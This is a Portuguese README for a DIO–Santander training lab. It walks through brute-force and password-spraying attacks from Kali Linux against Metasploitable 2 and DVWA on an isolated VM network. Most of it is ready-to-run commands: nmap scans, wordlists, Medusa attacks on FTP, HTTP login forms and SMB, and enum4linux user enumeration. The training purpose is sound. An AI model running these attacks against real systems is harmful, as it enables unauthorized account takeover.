# CyberSecureDIO 🛡️
Imersão Cyber Secure DIO - Santander.

## 📖 Índice

* [🧐 Sobre o Projeto](#1-🧐-sobre-o-projeto)
* [🚀 Começando](#2-🚀-começando)
    * [Pré-requisitos](#pré-requisitos)
* [💡 Uso e Ataques Simulados](#3-💡-uso-e-ataques-simulados)
    * [Ataque de Força Bruta (FTP)](#ataque-de-força-bruta-ftp)
    * [Ataque em Formulários Web (HTTP)](#ataque-em-formulários-web-http)
    * [Password Spraying (SMB)](#password-spraying-smb)

---

### 1. 🧐 Sobre o Projeto

O objetivo do projeto é simular, documentar e compartilhar ataques práticos a alvos didáticos.

Utilizaremos o sistema **Kali Linux** e ferramentas como o **Medusa** para analisar ambientes vulneráveis (como por exemplo, **Metasploitable 2** e **DVWA**), simulando cenários de ataque de força bruta e outras técnicas de segurança.

---

### 2. 🚀 Começando

Este guia é para configurar o ambiente de laboratório para as simulações.

#### Pré-requisitos

Para replicar os testes, você precisará de dois sistemas operacionais em máquinas virtuais (VMs) no VirtualBox:

* **Kali Linux** (Máquina Atacante)
* **Metasploitable 2** (Máquina Alvo Vulnerável)

> **Configuração de Rede:** É fundamental configurar a rede de ambas as VMs no VirtualBox como **Rede Interna (Host-Only)** para isolar o ambiente de teste da sua rede principal.

---

### 3. 💡 Uso e Ataques Simulados

Os IPs utilizados nos exemplos (como o `192.168.56.103`) referem-se ao **host alvo** na rede interna configurada.

#### Ataque de Força Bruta (FTP)

Simulação de ataque de força bruta contra o serviço FTP, comum em sistemas legados.

* **Verificar as Portas do Alvo:** Use o `nmap` para escanear portas e serviços ativos no host alvo.
    ```bash
    nmap -sV -p 21,22,80,445,139 192.168.56.103
    ```

* **Verificar Acesso Direto ao FTP:** Tentar acesso manual ao serviço.
    ```bash
    ftp 192.168.56.103
    ```

* **Criação de Wordlists:** Criar arquivos de texto para possíveis usuários e senhas.
    ```bash
    echo -e "user\nmsfadmin\nadmin\nroot" > usuarios.txt
    echo -e "123456\npassword\nqwerty\nmsfadmin" > senhas.txt
    ```

* **Executar o Ataque com Medusa (FTP):**
    ```bash
    medusa -h 192.168.56.103 -U usuarios.txt -P senhas.txt -M ftp -t 6
    ```

#### Ataque em Formulários Web (HTTP)

Simulação de ataque de força bruta aplicada a um formulário de login web (ex: DVWA).

* **Comando Medusa para HTTP/Formulário:**
    ```bash
    medusa -h 192.168.56.103 -U usuarios.txt -P senhas.txt -M http \
    -m PAGE: '/dvwa/login.php' \
    -m FORM: 'username=^USER^&password=^PASS^&login=login' \
    -m 'FAIL-Login failed' -t 6
    ```
    > **Explicação dos Parâmetros:**
    > * `-M http`: Define o módulo de ataque como HTTP.
    > * `-m PAGE`: Especifica o caminho do formulário de login.
    > * `-m FORM`: Simula os campos do formulário (`username=^USER^`, `password=^PASS^`).
    > * `-m 'FAIL-Login failed'`: String esperada em caso de **falha** de login. Se a resposta for diferente, o Medusa assume que o login foi bem-sucedido.

#### Password Spraying (SMB)

Técnica de *Password Spraying* para enumeração de usuários e ataque de força bruta em massa no protocolo SMB.

* **Enumeração de Usuários (Password Spraying):** Análise do host em busca de vulnerabilidades e enumeração de usuários com `enum4linux`.
    ```bash
    enum4linux -a 192.168.56.103 | tee enum4_output.txt
    ```
    *Todas as informações obtidas são gravadas em `enum4_output.txt`.*

* **Visualizar o Arquivo:**
    ```bash
    less enum4_output.txt
    ```

* **Criação de Wordlist de Usuários (SMB):**
    ```bash
    echo -e "user\nmafadmin\nservice" > smb_users.txt
    ```

* **Criação de Wordlist de Senhas (Spray):**
    ```bash
    echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas-spray.txt
    ```

* **Simulando Ataque (SMB):**
    ```bash
    medusa -h 192.168.56.103 -U smb_users.txt -P senhas-spray.txt -M smbnt -t 2 -T 50
    ```
    > **Observação:** `-M smbnt` é o método específico para ataques via SMB. `-t 2` (threads/usuários paralelos) e `-T 50` (hosts paralelos) otimizam a execução do ataque.

* **Teste de Validação de Ataque (smbclient):**
    ```bash
    smbclient -L //192.168.56.103 -U msfadmin
    ```

---

### 🤝 Conclusão

> **"A segurança falha, quando o básico é negligenciado."** - Isadora Ferrão

---
